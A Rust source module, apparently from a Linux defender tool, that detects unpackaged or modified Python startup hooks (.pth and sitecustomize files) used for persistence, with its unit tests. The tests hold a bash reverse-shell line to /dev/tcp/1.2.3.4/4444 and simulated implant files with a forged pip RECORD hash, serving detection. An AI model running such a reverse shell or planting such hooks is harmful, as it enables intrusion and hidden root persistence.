//! Python startup hooks.
//!
//! The interpreter runs code from its site directories every time it starts,
//! before the script it was asked to run:
//!
//! - any line of a `.pth` file that begins with `import` is executed;
//! - `sitecustomize.py` and `usercustomize.py` are imported automatically.
//!
//! On a box where root cron jobs, apt hooks and management agents are Python,
//! that is persistence which fires as root without any service, timer or
//! crontab entry to give it away. Packaged hooks exist (setuptools ships an
//! executable `.pth`), so files a package installed unchanged are skipped;
//! unpackaged files and packaged files that were modified are reported.
//!
//! Virtualenvs under `/opt`, `/srv` and `/var/www` (found by their
//! `pyvenv.cfg`) are searched too, since that is where scored Python apps
//! run. No system package owns a venv's files, so there, and for anything pip
//! installed system-wide, a file counts as owned when a `*.dist-info/RECORD`
//! lists it with a matching SHA-256 **and** that RECORD (and its directory)
//! is root-owned and not group- or world-writable. App venvs are usually
//! owned by the app account, the same account a webshell runs as, and that
//! account could append its own `evil.pth,sha256=...` line: a match there is
//! noted but the file is still judged on its contents, so an `import` line is
//! always reported. A RECORD entry with a different hash is reported: pip
//! installed that file and something changed it since.
//!
//! This is read-only: the operator decides what a hook is before it goes.

use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};
use walkdir::WalkDir;

use crate::core::pkg::PkgVerifier;
use crate::core::scan::{read_text_file, references_untrusted_dir, suspicious_matches};
use crate::core::{Action, DefenderContext, Finding, Result, Severity, Verdict, collect_accounts};

/// System library roots holding `python*` directories.
const SYSTEM_LIB_ROOTS: &[&str] = &["/usr/lib", "/usr/local/lib", "/usr/lib64"];
/// Per-user library root, relative to the account's home directory.
const USER_LIB_ROOT: &str = ".local/lib";
/// How deep below a `python*` directory hooks are looked for:
/// `python3.10/sitecustomize.py` is depth 1, `python3/dist-packages/x.pth` depth 2.
const MAX_DEPTH: usize = 2;
/// Modules the interpreter imports by name at startup.
const CUSTOMIZE_MODULES: &[&str] = &["sitecustomize.py", "usercustomize.py"];
/// Where application virtualenvs live.
const VENV_ROOTS: &[&str] = &["/opt", "/srv", "/var/www"];
/// How deep below a root a `pyvenv.cfg` is looked for:
/// `/var/www/html/app/.venv/pyvenv.cfg` is depth 4.
const VENV_SEARCH_DEPTH: usize = 5;
/// Directories never descended into while looking for venvs: large, and no
/// venv lives inside them.
const VENV_SKIP_DIRS: &[&str] = &[
    "node_modules",
    ".git",
    "site-packages",
    "dist-packages",
    "__pycache__",
];

/// What pip's install records say about a file.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PipRecord {
    /// Listed with this exact SHA-256 in a RECORD only root can rewrite:
    /// pip put it there unchanged.
    Matches,
    /// Listed with this exact SHA-256, but only in a RECORD that a non-root
    /// account can rewrite. An app venv is usually owned by the same account a
    /// webshell runs as, so the attacker can add their own line: this proves
    /// nothing and the file is judged on its contents.
    MatchesUnprotected,
    /// Listed, but the file's hash differs: changed after install.
    Differs,
    /// Not listed in any RECORD.
    Absent,
}

/// One startup hook a package did not install.
#[derive(Debug)]
pub struct Hook {
    /// The hook file.
    pub path: PathBuf,
    /// Lines that run code (for a `.pth`) or that look dangerous.
    pub lines: Vec<String>,
    /// Why it was flagged.
    pub reasons: Vec<&'static str>,
    /// Whether the code itself matches a known-dangerous pattern.
    pub dangerous: bool,
}

/// Report Python startup hooks that no package owns.
pub fn run(ctx: &DefenderContext) -> Result {
    let verifier = PkgVerifier::new();
    let mut roots: Vec<PathBuf> = SYSTEM_LIB_ROOTS.iter().map(PathBuf::from).collect();
    if let Ok(accounts) = collect_accounts() {
        roots.extend(accounts.iter().map(|a| a.home.join(USER_LIB_ROOT)));
    }

    let venvs: Vec<PathBuf> = VENV_ROOTS
        .iter()
        .flat_map(|r| find_venvs(Path::new(r)))
        .collect();
    ctx.debug(&format!("{} virtualenv(s) found", venvs.len()));

    // (file, whether it is inside a venv)
    let mut candidates: Vec<(PathBuf, bool)> = roots
        .iter()
        .flat_map(|r| hook_candidates(r))
        .map(|p| (p, false))
        .collect();
    for venv in &venvs {
        candidates.extend(
            venv_lib_roots(venv)
                .iter()
                .flat_map(|r| hook_candidates(r))
                .map(|p| (p, true)),
        );
    }
    ctx.debug(&format!(
        "{} Python startup file(s) found",
        candidates.len()
    ));

    let mut flagged = 0u32;
    for (path, in_venv) in candidates {
        if let Some(hook) = inspect(&path, &verifier, in_venv, record_is_protected) {
            flagged += 1;
            report(ctx, &hook);
        }
    }

    ctx.log_msg(&format!(
        "[✓] Python startup hook audit: {} unpackaged or modified hook(s)",
        flagged
    ));
    Ok(())
}

/// `.pth`, `sitecustomize.py` and `usercustomize.py` files under the
/// `python*` directories of `lib_root`.
fn hook_candidates(lib_root: &Path) -> Vec<PathBuf> {
    let Ok(entries) = std::fs::read_dir(lib_root) else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().starts_with("python"))
        .flat_map(|e| {
            WalkDir::new(e.path())
                .max_depth(MAX_DEPTH)
                .into_iter()
                .filter_map(|x| x.ok())
                .filter(|x| x.file_type().is_file())
                .map(|x| x.into_path())
                .filter(|p| is_hook_name(p))
                .collect::<Vec<_>>()
        })
        .collect()
}

/// Whether the interpreter treats a file with this name as a startup hook.
fn is_hook_name(path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    name.ends_with(".pth") || CUSTOMIZE_MODULES.contains(&name)
}

/// Virtualenv roots below `root`: directories holding a `pyvenv.cfg`.
/// Symlinks are not followed.
fn find_venvs(root: &Path) -> Vec<PathBuf> {
    WalkDir::new(root)
        .max_depth(VENV_SEARCH_DEPTH)
        .into_iter()
        .filter_entry(|e| {
            !(e.file_type().is_dir()
                && VENV_SKIP_DIRS.contains(&e.file_name().to_string_lossy().as_ref()))
        })
        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().is_file() && e.file_name() == "pyvenv.cfg")
        .filter_map(|e| e.path().parent().map(Path::to_path_buf))
        .collect()
}

/// A venv's library roots holding `python*` directories. `lib64` is often a
/// symlink to `lib`; it is then skipped so no file is reported twice.
fn venv_lib_roots(venv: &Path) -> Vec<PathBuf> {
    let lib = venv.join("lib");
    let lib64 = venv.join("lib64");
    let mut roots = vec![lib.clone()];
    let is_link = std::fs::symlink_metadata(&lib64).is_ok_and(|m| m.file_type().is_symlink());
    if lib64.is_dir() && !is_link {
        roots.push(lib64);
    }
    roots
}

/// Judge one candidate. `None` when a package, or pip under a RECORD only
/// root can rewrite, installed it unchanged, or it runs nothing.
///
/// `record_trusted` decides whether a RECORD file is out of a non-root
/// account's reach; it is a parameter so tests need not run as root.
fn inspect(
    path: &Path,
    verifier: &PkgVerifier,
    in_venv: bool,
    record_trusted: fn(&Path) -> bool,
) -> Option<Hook> {
    // No system package installs into a venv, so the check is skipped there.
    // Elsewhere a file must match its package's checksum, not merely be owned:
    // an edited packaged .pth is still owned.
    let mut changed_since: Option<&'static str> = None;
    if !in_venv {
        if verifier.is_pristine(path) {
            return None;
        }
        if verifier.owner(path).is_some() {
            changed_since = Some("changed since its package installed it");
        }
    }
    let record = pip_record(path, record_trusted);
    match record {
        PipRecord::Matches if changed_since.is_none() => return None,
        PipRecord::Differs => {
            changed_since = Some("changed since pip installed it (RECORD hash differs)");
        }
        _ => {}
    }
    let contents = read_text_file(path).unwrap_or_default();
    let is_pth = path.extension().is_some_and(|x| x == "pth");
    let mut hook = classify(path, &contents, is_pth);
    if let Some(reason) = changed_since {
        hook.get_or_insert_with(|| Hook {
            path: path.to_path_buf(),
            lines: Vec::new(),
            reasons: Vec::new(),
            dangerous: false,
        })
        .reasons
        .push(reason);
    }
    if record == PipRecord::MatchesUnprotected
        && let Some(h) = hook.as_mut()
    {
        h.reasons
            .push("listed in a pip RECORD that a non-root account can rewrite");
    }
    hook
}

/// True when the RECORD file and its `*.dist-info` directory are owned by
/// root and not writable by group or others, so only root could have added a
/// line to it. System-wide pip under `/usr/local/lib` usually passes; an app
/// venv owned by the app account does not.
fn record_is_protected(record: &Path) -> bool {
    let safe = |p: &Path| {
        std::fs::symlink_metadata(p).is_ok_and(|m| root_only_writable(m.uid(), m.mode()))
    };
    safe(record) && record.parent().is_some_and(safe)
}

/// Whether a file with this owner and mode can only be written by root.
pub fn root_only_writable(uid: u32, mode: u32) -> bool {
    uid == 0 && mode & 0o022 == 0
}

/// Look `path` up in the RECORD files of the `*.dist-info` directories next
/// to it (a site directory) and compare its SHA-256.
///
/// A match counts only in a RECORD `record_trusted` accepts; a match in any
/// other RECORD is [`PipRecord::MatchesUnprotected`].
fn pip_record(path: &Path, record_trusted: fn(&Path) -> bool) -> PipRecord {
    let (Some(site), Some(name)) = (path.parent(), path.file_name()) else {
        return PipRecord::Absent;
    };
    let Ok(bytes) = std::fs::read(path) else {
        return PipRecord::Absent;
    };
    let digest = format!("sha256={}", b64_urlsafe_nopad(&Sha256::digest(&bytes)));
    let (mut trusted, mut untrusted) = (Vec::new(), Vec::new());
    for entry in std::fs::read_dir(site).into_iter().flatten().flatten() {
        if !entry.file_name().to_string_lossy().ends_with(".dist-info") {
            continue;
        }
        let record = entry.path().join("RECORD");
        if let Some(text) = read_text_file(&record) {
            if record_trusted(&record) {
                trusted.push(text);
            } else {
                untrusted.push(text);
            }
        }
    }
    let rel = name.to_string_lossy();
    if record_verdict(&trusted, &rel, &digest) == PipRecord::Matches {
        return PipRecord::Matches;
    }
    trusted.extend(untrusted);
    match record_verdict(&trusted, &rel, &digest) {
        PipRecord::Matches => PipRecord::MatchesUnprotected,
        other => other,
    }
}

/// Decide from RECORD texts whether `rel` (a path relative to the site
/// directory) is listed with `digest` (`sha256=<urlsafe base64>`).
/// RECORD is CSV of `path,hash,size`; the path is taken as everything before
/// the last two commas so a comma in it does not split it.
pub fn record_verdict(records: &[String], rel: &str, digest: &str) -> PipRecord {
    let mut listed = false;
    for line in records.iter().flat_map(|r| r.lines()) {
        let mut parts = line.rsplitn(3, ',');
        let (_size, hash, file) = (parts.next(), parts.next(), parts.next());
        let (Some(hash), Some(file)) = (hash, file) else {
            continue;
        };
        if file.trim_matches('"') != rel {
            continue;
        }
        if hash == digest {
            return PipRecord::Matches;
        }
        listed = true;
    }
    if listed {
        PipRecord::Differs
    } else {
        PipRecord::Absent
    }
}

/// URL-safe base64 without padding, as RECORD hashes are written (PEP 376).
pub fn b64_urlsafe_nopad(bytes: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let n = chunk
            .iter()
            .enumerate()
            .fold(0u32, |n, (i, b)| n | (u32::from(*b) << (16 - 8 * i)));
        // A chunk of k bytes carries k + 1 sextets.
        for i in 0..=chunk.len() {
            out.push(ALPHABET[((n >> (18 - 6 * i)) & 0x3f) as usize] as char);
        }
    }
    out
}

/// Decide whether an unpackaged hook file is worth reporting, from its text.
///
/// A `.pth` with no `import` line only extends `sys.path`; it matters when a
/// path it adds is world-writable. A customize module always runs code.
pub fn classify(path: &Path, contents: &str, is_pth: bool) -> Option<Hook> {
    let mut reasons = Vec::new();
    let mut lines = Vec::new();

    if is_pth {
        lines = executable_pth_lines(contents);
        if !lines.is_empty() {
            reasons.push("runs code at every interpreter start");
        }
        let writable: Vec<String> = contents
            .lines()
            .map(str::trim)
            .filter(|l| l.starts_with('/') && references_untrusted_dir(&format!("{l}/")))
            .map(str::to_string)
            .collect();
        if !writable.is_empty() {
            reasons.push("adds a world-writable directory to sys.path");
            lines.extend(writable);
        }
    } else {
        reasons.push("imported automatically at every interpreter start");
    }

    if reasons.is_empty() {
        return None;
    }
    let dangerous_code = suspicious_matches(contents);
    let dangerous = !dangerous_code.is_empty();
    reasons.extend(dangerous_code);
    Some(Hook {
        path: path.to_path_buf(),
        lines,
        reasons,
        dangerous,
    })
}

/// `.pth` lines the interpreter executes: those starting with `import`
/// followed by a space or tab (see the `site` module documentation).
pub fn executable_pth_lines(contents: &str) -> Vec<String> {
    contents
        .lines()
        .filter(|l| l.starts_with("import ") || l.starts_with("import\t"))
        .map(str::to_string)
        .collect()
}

/// Emit a finding for one unpackaged or modified hook.
fn report(ctx: &DefenderContext, hook: &Hook) {
    ctx.log_evidence_file(&hook.path);
    let severity = if hook.dangerous {
        Severity::Critical
    } else {
        Severity::High
    };
    let shown = if hook.lines.is_empty() {
        "(whole module)".to_string()
    } else {
        hook.lines.join("\n")
    };
    ctx.emit(
        Finding::new(
            severity,
            "python_startup",
            format!("Python startup hook {}", hook.path.display()),
            format!(
                "File: {}\nReasons: {}\nCode:\n{}",
                hook.path.display(),
                hook.reasons.join(", "),
                shown
            ),
        )
        .with_path(hook.path.clone())
        .with_context("reasons", hook.reasons.join(", "))
        .with_context("code", shown)
        .with_verdict(
            Verdict::Investigate,
            "No package installed this file as it stands, and Python runs it before every script, \
             including root cron jobs and apt hooks. If you did not put it there, \
             quarantine it.",
        )
        .with_action(Action::Delete(hook.path.clone())),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_import_lines_execute() {
        let pth = "/opt/lib\nimport os; os.system('id')\n# import nothing\n  import indented\nimport\tsys\n";
        assert_eq!(
            executable_pth_lines(pth),
            vec!["import os; os.system('id')", "import\tsys"]
        );
    }

    #[test]
    fn a_path_only_pth_is_ignored() {
        assert!(classify(Path::new("x.pth"), "/opt/vendor/lib\n", true).is_none());
    }

    #[test]
    fn an_executing_pth_is_reported() {
        let hook = classify(Path::new("x.pth"), "import evil\n", true).unwrap();
        assert_eq!(hook.lines, vec!["import evil"]);
    }

    #[test]
    fn a_pth_adding_tmp_to_the_path_is_reported() {
        let hook = classify(Path::new("x.pth"), "/tmp/.x\n", true).unwrap();
        assert!(
            hook.reasons
                .contains(&"adds a world-writable directory to sys.path")
        );
    }

    #[test]
    fn a_customize_module_is_always_reported() {
        let hook = classify(Path::new("sitecustomize.py"), "", false).unwrap();
        assert!(!hook.dangerous);
    }

    #[test]
    fn a_reverse_shell_hook_is_dangerous() {
        let code = "import os; os.system('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1')\n";
        assert!(classify(Path::new("x.pth"), code, true).unwrap().dangerous);
    }

    #[test]
    fn hook_names() {
        assert!(is_hook_name(Path::new(
            "/usr/lib/python3/dist-packages/a.pth"
        )));
        assert!(is_hook_name(Path::new(
            "/usr/lib/python3.10/sitecustomize.py"
        )));
        assert!(!is_hook_name(Path::new("/usr/lib/python3.10/site.py")));
    }

    #[test]
    fn candidates_are_found_below_python_dirs_only() {
        let tmp = tempfile::TempDir::new().unwrap();
        let site = tmp.path().join("python3.10/site-packages");
        std::fs::create_dir_all(&site).unwrap();
        std::fs::write(site.join("evil.pth"), "import x\n").unwrap();
        std::fs::create_dir_all(tmp.path().join("other")).unwrap();
        std::fs::write(tmp.path().join("other/evil.pth"), "import x\n").unwrap();

        let found = hook_candidates(tmp.path());
        assert_eq!(found, vec![site.join("evil.pth")]);
    }

    #[test]
    fn base64_matches_pip_record_encoding() {
        assert_eq!(b64_urlsafe_nopad(b""), "");
        assert_eq!(b64_urlsafe_nopad(b"f"), "Zg");
        assert_eq!(b64_urlsafe_nopad(b"fo"), "Zm8");
        assert_eq!(b64_urlsafe_nopad(b"foo"), "Zm9v");
        assert_eq!(b64_urlsafe_nopad(&[0xfb, 0xff]), "-_8");
        // sha256("") as pip writes it.
        assert_eq!(
            b64_urlsafe_nopad(&Sha256::digest(b"")),
            "47DEQpj8HBSa-_TImW-5JCeuQeRkm5NMpJWZG3hSuFU"
        );
    }

    #[test]
    fn pip_records_decide_ownership() {
        let records = vec![
            "setuptools/__init__.py,sha256=aaa,10\n\
             distutils-precedence.pth,sha256=good,151\n\
             \"odd,name.pth\",sha256=x,1\n"
                .to_string(),
        ];
        let verdict = |rel, d| record_verdict(&records, rel, d);
        assert_eq!(
            verdict("distutils-precedence.pth", "sha256=good"),
            PipRecord::Matches
        );
        assert_eq!(
            verdict("distutils-precedence.pth", "sha256=evil"),
            PipRecord::Differs
        );
        assert_eq!(verdict("evil.pth", "sha256=good"), PipRecord::Absent);
        assert_eq!(verdict("odd,name.pth", "sha256=x"), PipRecord::Matches);
    }

    #[test]
    fn venv_hooks_are_found_and_pip_installed_ones_pass() {
        let tmp = tempfile::TempDir::new().unwrap();
        let venv = tmp.path().join("app/.venv");
        let site = venv.join("lib/python3.12/site-packages");
        std::fs::create_dir_all(site.join("setuptools-70.0.dist-info")).unwrap();
        std::fs::write(venv.join("pyvenv.cfg"), "home = /usr/bin\n").unwrap();
        let shim = "import os; var = 'SETUPTOOLS_USE_DISTUTILS'\n";
        std::fs::write(site.join("distutils-precedence.pth"), shim).unwrap();
        std::fs::write(site.join("evil.pth"), "import evil\n").unwrap();
        let digest = b64_urlsafe_nopad(&Sha256::digest(shim.as_bytes()));
        std::fs::write(
            site.join("setuptools-70.0.dist-info/RECORD"),
            format!("distutils-precedence.pth,sha256={digest},{}\n", shim.len()),
        )
        .unwrap();
        // A venv's own site-packages is not walked for further venvs.
        std::fs::write(site.join("pyvenv.cfg"), "").unwrap();

        assert_eq!(find_venvs(tmp.path()), vec![venv.clone()]);
        let mut found: Vec<PathBuf> = venv_lib_roots(&venv)
            .iter()
            .flat_map(|r| hook_candidates(r))
            .collect();
        found.sort();
        assert_eq!(
            found,
            vec![site.join("distutils-precedence.pth"), site.join("evil.pth")]
        );
        let v = PkgVerifier::with_manager(crate::core::pkg::PkgManager::Unknown);
        let trusted: fn(&Path) -> bool = |_| true;
        let untrusted: fn(&Path) -> bool = |_| false;
        let shim_path = site.join("distutils-precedence.pth");
        assert!(inspect(&shim_path, &v, true, trusted).is_none());
        assert!(inspect(&site.join("evil.pth"), &v, true, trusted).is_some());

        // The same match in a RECORD the venv owner can rewrite proves
        // nothing: the import line is still reported.
        let unprotected = inspect(&shim_path, &v, true, untrusted)
            .expect("an app-writable RECORD does not hide an import line");
        assert!(unprotected.reasons.iter().any(|r| r.contains("non-root")));

        // The attack from review: append the implant's own hash to a RECORD.
        let evil = "import evil\n";
        let evil_digest = b64_urlsafe_nopad(&Sha256::digest(evil.as_bytes()));
        let record = site.join("setuptools-70.0.dist-info/RECORD");
        let mut text = std::fs::read_to_string(&record).unwrap();
        text.push_str(&format!("evil.pth,sha256={evil_digest},{}\n", evil.len()));
        std::fs::write(&record, text).unwrap();
        assert!(inspect(&site.join("evil.pth"), &v, true, untrusted).is_some());

        // Harmless on its own (a path-only .pth), so only the hash flags it.
        std::fs::write(&shim_path, "/opt/vendor\n").unwrap();
        let tampered = inspect(&shim_path, &v, true, trusted)
            .expect("a changed pip file is reported even if it runs nothing");
        assert!(tampered.reasons.iter().any(|r| r.contains("RECORD")));
    }

    #[test]
    fn only_root_owned_unwritable_records_are_protected() {
        assert!(root_only_writable(0, 0o100644));
        assert!(!root_only_writable(0, 0o100664));
        assert!(!root_only_writable(0, 0o100646));
        assert!(!root_only_writable(33, 0o100644));
    }
}
